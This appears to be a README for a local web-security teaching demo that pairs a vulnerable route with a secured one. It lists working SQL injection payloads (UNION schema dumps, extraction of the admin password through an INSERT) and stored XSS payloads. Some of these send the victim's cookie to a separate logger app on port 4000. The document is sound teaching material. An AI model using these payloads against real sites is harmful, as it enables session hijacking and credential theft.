This demo targets the `remote-logger` app directly on `http://localhost:4000`.
Start `remote-logger` (`npm start` in that folder, listens on port 4000)
alongside this app before injecting the payload below.

This app itself listens on `http://localhost:3000` and has two versions of
the same demo:

- `/demo1-vulnerable` - naive string-concatenated SQL and unescaped HTML output
- `/demo1-secured` - prepared statements and HTML escaping

### Demo account credentials

The database is seeded in-memory on startup (`src/lib/database.ts`) with
these test users. All accounts share the same password.

| Username | Password | Role  |
| -------- | -------- | ----- |
| alice    | password | admin |
| bobby    | password | user  |
| charlie  | password | user  |
| danny    | password | user  |

## SQL injection examples (`/demo1-vulnerable` - Search User by Name)

The search query is built as:

```
SELECT * FROM users WHERE username = '${name}'
```

Try entering these into the "Search User by Name" field:

- `' OR role='admin` - returns every admin account, regardless of username:
  ```
  SELECT * FROM users WHERE username = '' OR role='admin'
  ```
- `' OR '1'='1` - always-true condition, returns every user:
  ```
  SELECT * FROM users WHERE username = '' OR '1'='1'
  ```
- `nonexistent' OR 1=1 -- ` - uses a SQL comment (`--`) to discard the
  trailing quote, so anything after it is ignored:
  ```
  SELECT * FROM users WHERE username = 'nonexistent' OR 1=1 -- '
  ```
- `' UNION SELECT 1, 'fake', 'fake', 'admin' -- ` - injects a fabricated
  admin row into the results using `UNION SELECT`:
  ```
  SELECT * FROM users WHERE username = '' UNION SELECT 1, 'fake', 'fake', 'admin' -- '
  ```
- `' UNION SELECT rootpage, name, sql, type FROM sqlite_master -- ` - dumps
  the database schema via SQLite's `sqlite_master` table:
  ```
  SELECT * FROM users WHERE username = '' UNION SELECT rootpage, name, sql, type FROM sqlite_master -- '
  ```

The secured version (`/demo1-secured`) uses a parameterized query
(`WHERE username = ?`), so none of the above breaks out of the string.

## Comment injection ideas (`/demo1-vulnerable` - Leave a Comment)

The comment field feeds two separate vulnerabilities: the value is
concatenated directly into an `INSERT` statement, and it is later rendered
into the page with `<%- %>` (unescaped) and via `innerHTML` on the client,
so anything stored is replayed as live HTML/JS for every visitor.

### Stored XSS payloads

- `<script>alert(document.cookie)</script>` - simplest proof that injected
  script executes.
- `<img src=x onerror="alert(document.cookie)">` - executes without a
  `<script>` tag, useful if script tags are filtered.
- `<script>fetch('http://localhost:4000/hamster.jpg?cookie='+encodeURIComponent(document.cookie))</script>`
  - exfiltrates the victim's cookie to `remote-logger` using `fetch`
    instead of an `Image` object.
- To inject the image that extracts the cookie (used with `remote-logger`
  running on port 4000):

  ```html
  <script>
    var img = new Image();
    img.src =
      "http://localhost:4000/hamster.jpg?cookie=" +
      encodeURIComponent(document.cookie);
    document.body.appendChild(img);
  </script>
  ```

### SQL injection via the comment field

The insert query is built as:

```
INSERT INTO comments (comment) VALUES ('${comment}')
```

- `'), ((SELECT password FROM users WHERE role='admin' LIMIT 1)) -- ` -
  closes the first row's value, then uses SQLite's multi-row `VALUES
  (...), (...)` syntax to insert a second row whose comment text is the
  admin's password, extracted via a scalar subquery. The trailing `-- `
  comments out the leftover `')` the template appends:
  ```
  INSERT INTO comments (comment) VALUES (''), ((SELECT password FROM users WHERE role='admin' LIMIT 1)) -- ')
  ```
  Reload `/demo1-vulnerable` afterwards and the admin's password appears
  as a comment in the list - the injected data is exfiltrated through the
  page itself, no external listener needed.
- Note: stacked queries (e.g. `'); DROP TABLE comments; --`) will not run
  here because `sqlite3`'s `db.run` only prepares the first statement in
  the string - a useful teaching point on why some injections are
  driver/database dependent even when the concatenation bug is identical.

The secured version (`/demo1-secured`) uses a parameterized `INSERT`
(`VALUES (?)`) and escapes the value with `escape-html` before storing it,
so both the SQL injection and the stored XSS are neutralized.
